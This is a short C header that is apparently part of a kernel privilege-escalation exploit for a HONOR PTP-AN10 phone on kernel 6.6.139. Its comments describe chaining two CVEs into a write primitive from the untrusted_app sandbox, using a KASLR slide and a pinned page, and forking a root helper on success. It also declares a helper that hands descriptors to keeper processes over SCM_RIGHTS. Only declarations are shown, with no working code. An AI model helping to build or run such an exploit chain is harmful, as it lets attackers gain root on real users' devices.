#ifndef HYBRID_143466_H
#define HYBRID_143466_H

#include <stdint.h>
#include "profile.h"

/* CVE-2026-143204 Stage A + CVE-2026-143466 stale-pinet6 write primitive
 * for HONOR PTP-AN10 / 6.6.139, app-domain (untrusted_app) prototype.
 * `slide` is the KASLR slide, `P` the direct-map address of the controlled
 * user page `page`, which is pinned by the caller (mlock + vmsplice).
 * This function never returns: on failure it parks to keep hazardous fds
 * alive; on success it parks after forking the root helper child. */
__attribute__((noreturn))
void hybrid_143466_run(uint64_t slide, uint64_t P, unsigned char *page);

/* Bridge into uar_61821.c's Stage A keeper pool (kfd-hold0..2).  Duplicates
 * the given descriptors into the detached keepers via SCM_RIGHTS; the
 * caller's own descriptors stay open.  Returns 1 only when every batch was
 * accepted by at least one keeper. */
int uar_61821_keeper_hold_fds(const int *fds, unsigned int count);

#endif
